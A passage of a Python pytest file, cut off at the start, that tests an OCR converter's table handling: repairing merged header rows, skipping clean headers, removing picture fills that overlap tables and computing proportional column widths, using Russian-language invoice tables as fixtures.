        "<tr><th>№</th><th>Наименование</th><th>Адрес</th>"
        '<th colspan="2">Стоимость и кол-во</th><th>Итого</th></tr>'
        "<tr><td>1</td><td>Услуга</td><td>г.Шымкент</td>"
        "<td>979,14</td><td>151</td><td>147 850</td></tr>"
        "</table>"
    )
    titles = [
        "№",
        "Наименование услуги",
        "Адрес объекта",
        "Стоимость услуги за 1 день",
        "Общее количество дней",
        "Общая стоимость",
    ]
    call_idx = 0

    def fake_runner(_path: Path, **_kw: object) -> list[indra_ocr.OcrPage]:
        nonlocal call_idx
        txt = titles[call_idx]
        call_idx += 1
        return [
            indra_ocr.OcrPage(
                index=0,
                width=120.0,
                height=80.0,
                blocks=[indra_ocr.OcrBlock("Text", (10, 10, 110, 70), txt)],
            )
        ]

    repaired = indra_ocr._repair_merged_header_row(
        broken_html, table_png, ocr_fn=fake_runner, tag="test"
    )
    assert call_idx == 6
    assert "colspan" not in repaired
    assert repaired.count("<th>") == 6
    assert "<th>Стоимость услуги за 1 день</th>" in repaired
    assert "<th>Общее количество дней</th>" in repaired
    # Строка тела таблицы осталась байт-в-байт нетронутой
    assert (
        "<tr><td>1</td><td>Услуга</td><td>г.Шымкент</td>"
        "<td>979,14</td><td>151</td><td>147 850</td></tr>"
    ) in repaired


def test_repair_merged_header_row_skips_clean_header(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Ровная шапка не вызывает повторный OCR ячеек."""
    from colibri_converter.render import indra_ocr

    fake_boxes = [(c * 100 + 2, 4, (c + 1) * 100 - 2, 76) for c in range(4)]
    monkeypatch.setattr(indra_ocr, "_detect_table_header_cell_boxes", lambda _png: fake_boxes)

    clean_html = (
        "<table>"
        "<tr><th>№</th><th>Услуга</th><th>Цена</th><th>Сумма</th></tr>"
        "<tr><td>1</td><td>ТО</td><td>100</td><td>100</td></tr>"
        "</table>"
    )
    calls = 0

    def fail_runner(_path: Path, **_kw: object) -> list[indra_ocr.OcrPage]:
        nonlocal calls
        calls += 1
        return []

    out = indra_ocr._repair_merged_header_row(clean_html, b"png", ocr_fn=fail_runner)
    assert out == clean_html
    assert calls == 0


def test_remove_pictures_overlapping_tables_keeps_stamps_below() -> None:
    """Заливка ячеек внутри Table удаляется из картинок, печати ниже таблицы сохраняются."""
    from colibri_converter.render.indra_ocr import (
        OcrBlock,
        OcrPage,
        remove_pictures_overlapping_tables,
    )

    page = OcrPage(
        index=0,
        width=1000.0,
        height=1400.0,
        blocks=[
            OcrBlock("Table", (50.0, 200.0, 950.0, 600.0), "<table><tr><td>A</td></tr></table>"),
            OcrBlock("Picture", (60.0, 210.0, 940.0, 310.0), "", image_bytes=b"hdrfill"),
            OcrBlock("Picture", (450.0, 820.0, 620.0, 980.0), "", image_bytes=b"stamp"),
        ],
    )
    removed = remove_pictures_overlapping_tables([page])
    assert removed == 1
    pics = [b for b in page.blocks if b.label == "Picture"]
    assert len(pics) == 1 and pics[0].image_bytes == b"stamp"


def test_proportional_col_widths_gives_wide_text_more_space() -> None:
    """Широкий текст в колонке получает больше ширины, чем колонка с номером."""
    from colibri_converter.render.indra_ocr import _compute_proportional_col_widths

    placements = [
        (0, 0, 1, 1, {"runs": [("№", True, False, False)]}),
        (
            0,
            1,
            1,
            1,
            {
                "runs": [
                    (
                        "Наименование работ (услуг) согласно технической спецификации",
                        True,
                        False,
                        False,
                    )
                ]
            },
        ),
        (0, 2, 1, 1, {"runs": [("Кол-во", True, False, False)]}),
        (1, 0, 1, 1, {"runs": [("1", False, False, False)]}),
        (1, 1, 1, 1, {"runs": [("Услуги доступа к сети Интернет", False, False, False)]}),
        (1, 2, 1, 1, {"runs": [("1", False, False, False)]}),
    ]
    widths = _compute_proportional_col_widths(placements, 3, 10000)
    assert sum(widths) == 10000
    assert widths[1] > widths[0] * 2
    assert widths[1] > widths[2] * 1.8
